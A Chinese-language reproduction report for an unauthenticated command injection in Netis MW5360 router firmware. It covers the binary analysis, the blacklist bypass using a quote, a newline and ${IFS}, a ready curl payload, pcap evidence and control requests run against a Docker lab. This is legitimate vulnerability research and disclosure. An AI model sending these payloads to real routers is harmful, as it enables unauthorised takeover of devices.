# VULN-mw5360-04-cmdinj-atcommand —— Netis MW5360 V1.0.1.7563 未授权 AT 诊断 atcommand 命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563
  （镜像 digest `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞：`/bin/netis.cgi` 的 AT 诊断 setter `atCommand`（0x414a0c）把请求字段 `atcommand`
  （0x427964）拼进 `chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult`
  （格式串 0x427980）后调用 `system()`（0x414c80）。黑名单只有 4 个字节
  （空格 ` 0x20`、`| 0x7c`、`; 0x3b`、`& 0x26`），**不包含单引号与换行**；
  `atcommand` 被单引号包着（`'%s'`），一个单引号就能提前结束引号，换行（0x0a）后跟一条
  带 `${IFS}` 的命令即可执行任意 OS 命令。**CWE-78**。
- 入口：`POST /cgi-bin/skk_set.cgi`，字段
  `at_command=1&atcommand=%27%0Aecho%24%7BIFS%7D<nonce>...%0A%23`
  未带任何 Cookie，`skk_get.cgi` 的 `routerState` 返回 `"login_flag":"0"` —— 未授权可达。
- 证据：
  - `evidence/VULN-mw5360-04-cmdinj-atcommand.pcap` —— 80 帧真实抓包，
    sha256 `c820be082fd0077a6e4c4b3fb3bd0e36d8e286068e45f238f90529589a85d9ff`，
    nonce `RV-fff534ffabf7f99edc1b5f83`
  - `poc/vuln-mw5360-04-cmdinj-atcommand.py` —— 独立可跑，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
- CVSS 3.1：`AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = **9.8 (Critical)**

## 2. 前置条件与边界

- **无需认证**：PoC 全程不带 Cookie，`routerState` 的 `login_flag` 为 `"0"`。
  `skk_set.cgi` 在 `IGD_CGI_FUN_MAP`（0x43a8c0）为 `flags=1`；`IGD_GetCgiHandler`（0x407900）
  在默认 MIB 下放行（`pMib+0xbe != 1` 或 `pMib+0xe1 == 0`）——镜像默认状态即命中。
- **入口条件**：请求必须带 `at_command` 字段且其 `atoi()` 非 0（否则 `atCommand` 直接返回
  0x7e=126，不进 system）；且必须带 `atcommand`。
- **注入语法**：`atcommand` 被 `'%s'` 单引号包着，所以黑名单之外需要：
  单引号（结束引号）+ 换行 `0x0a`（命令分隔，替代被禁的 `;`）+ `${IFS}`（替代被禁的空格）。
  黑名单不含单引号/换行，`0x2c` 等其它字符也不受限。
- **副作用**：handler 在 `system()` 前后各 `sleep(1)`（0x414b14 处的 `sleep(1)` 与
  SetDevWorkStatus 调用），所以一次请求约 1–2 秒（PoC 一次运行 ~9 s）。
- **无需非默认配置**：容器出厂状态即可触发。

## 3. 复现环境

- 镜像 digest：`sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
  （镜像名按 `docker images` 自发现，tag `:1.0.1.7563`）
- 固件：`MW5360_V1.0.1.7563`，sha256 `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
- 容器启动：`docker run -itdP --name mw5360_cmd7 <镜像>`，
  `docker port mw5360_cmd7 80/tcp` 得宿主端口（本次抓包时 56215）
- 容器内观测（lab 特有）：`docker exec <容器> /hostbin/busybox sh -c "cat /tmp/atmk_<nonce>"`

## 4. 可重跑步骤

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

docker run -itdP --name mw5360_cmd7 <镜像名>
PORT=$(docker port mw5360_cmd7 80/tcp | sed 's/.*://')

python3 poc/vuln-mw5360-04-cmdinj-atcommand.py --target http://127.0.0.1:$PORT

bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-04-cmdinj-atcommand.py \
     --target http://127.0.0.1:$PORT --cve VULN-mw5360-04-cmdinj-atcommand \
     --iface lo0 --capture-port $PORT --max-secs 30 --update-manifest

# 手工最小复现（atcommand 里是 ' <换行> echo${IFS}PWNED>/tmp/x <换行> # ）
curl -s --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-urlencode $'atcommand=\'\necho${IFS}PWNED>/tmp/x\n#' \
  --data 'at_command=1&app=at&wl_link=0'
docker exec mw5360_cmd7 /hostbin/busybox cat /tmp/x     # -> PWNED
```

## 5. 判定依据

### 5.1 静态（netis.cgi.mips，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 → setter 表 **0x43b2a0** 第 58 项
  `{"at_command", 0x414a0c (atCommand), 0, 0, 0}`（名字串 0x427958 "at_command"）。
- `atCommand` 0x414a0c：
  - 0x414a94 `get_form_value(params, "at_command")`；0x414ab0 `atoi()`，为 0 则返回 126
  - 0x414adc `get_form_value(params, "atcommand")`（0x427964）；NULL 则返回 126
  - 0x414b2c..0x414bdc 逐字节黑名单：`0x20`(空格) / `0x7c`(`|`) / `0x3b`(`;`) / `0x26`(`&`)，
    命中就 `RunSystemCmd("echo '' > /tmp/atResult &", "/tmp/atResult")` 并返回 126
    （不调用 system）
  - 0x414c70 `sprintf(buf, "chat -v -s '' '%s' 'OK' '' >  /dev/%s <  /dev/%s 2>/tmp/atResult"
    (0x427980), atcommand, ttyUSB0/1, ttyUSB0/1)` —— 两个 `%s` 设备名来自
    `GetManuFacturers()`（1 → ttyUSB1，否则 ttyUSB0；0x427970/0x427978）
  - 0x414c80 `system(buf)`（PLT 0x429ca0）
- 关键：`atcommand` 被单引号包住，黑名单不含 `'`(0x27) 和换行(0x0a)。payload
  `'\necho${IFS}...\n#` 把命令切成
  `chat -v -s '' ''` / `echo PWNED` / `#' 'OK' ...`（末行整行被 `#` 注释）。

### 5.2 动态（本次运行）

- `repro-verify.sh` 判读：`verdict=PASS`，`exit_code=0`，`pcap_packets=80`，
  `pcap_sha256=c820be082fd0077a6e4c4b3fb3bd0e36d8e286068e45f238f90529589a85d9ff`，
  `nonce=RV-fff534ffabf7f99edc1b5f83`
- tshark `-Y http`（8 帧 http，4 帧 urlencoded-form）：
  - frame 5/21: `GET /cgi-bin/skk_get.cgi?...app=routerState` → 200
  - frame 30/35: `POST skk_set.cgi` `at_command=1&atcommand=AT%2BCPIN%3F&app=at&wl_link=0` → 200（对照）
  - frame 44/49: `POST skk_set.cgi` `atcommand=%27%0Aecho%24%7BIFS%7DATPWN_RV_fff5...%3E%2Ftmp%2Fatmk_RV_fff5...%0A%23&app=at&wl_link=0` → 200（无 at_command 的对照）
  - frame 58/63: `POST skk_set.cgi` `at_command=1&atcommand=%27%3Becho%24%7BIFS%7D...%3B%23&app=at&wl_link=0` → 200（`;` 被黑名单拦下）
  - frame 72/76: `POST skk_set.cgi` `at_command=1&atcommand=%27%0Aecho%24%7BIFS%7DATPWN_RV_fff5...%3E%2Ftmp%2Fatmk_RV_fff5...%0A%23&app=at&wl_link=0` → 200
- 触发后容器内 `/tmp/atmk_RV_fff534ffabf7f99edc1b5f83` 内容 =
  `ATPWN_RV_fff534ffabf7f99edc1b5f83`（文件名与内容均含 nonce；触发前不存在）。

## 6. 对照表

| # | 请求（不带任何 Cookie） | 结果 |
|---|---|---|
| A | `GET skk_get.cgi?...app=routerState` | 200，`"login_flag":"0"` |
| B | `POST ... at_command=1&atcommand=AT+CPIN?` | 200 `["SUCCESS"]`；marker **不存在** |
| C | `POST ... atcommand=<payload>`（无 `at_command`） | 200 `["-1"]`；marker **不存在**（未分派到 atCommand） |
| D | `POST ... at_command=1&atcommand=';echo${IFS}…>…;#` | 200 `["SUCCESS"]`；marker **不存在**（`;` 被黑名单挡住，不进 system） |
| E | `POST ... at_command=1&atcommand='\necho${IFS}<nonce>>…\n#` | 200 `["SUCCESS"]`；marker **出现**，内容 `ATPWN_<nonce>` |

对照 D 证明黑名单真的在跑（`;` 被拦），E 证明换行绕过了它（`;` 被禁、换行没被禁）。

## 7. 没测 / 边界

- 只在 Docker 镜像（qemu-mipsel 用户态）测过，未在真机验证。
- `chat` 二进制/`/dev/ttyUSB0` 在容器里是否存在未确认（system() 的错误输出被
  `2>/tmp/atResult` 收走）；不影响注入成立 —— marker 已落盘。
- 未测 `GetManuFacturers()` 不同返回值造成的 ttyUSB0/ttyUSB1 分支差异（对注入无影响）。
- `skk_set.cgi` 的未授权可达性依赖镜像默认 MIB，未在设过口令/HTTP 认证的配置下测。
- 未进一步利用（持久化等）。

## 8. 参考

- CWE-78: Improper Neutralization of Special Elements used in an OS Command
- 静态依据地址见 §5.1
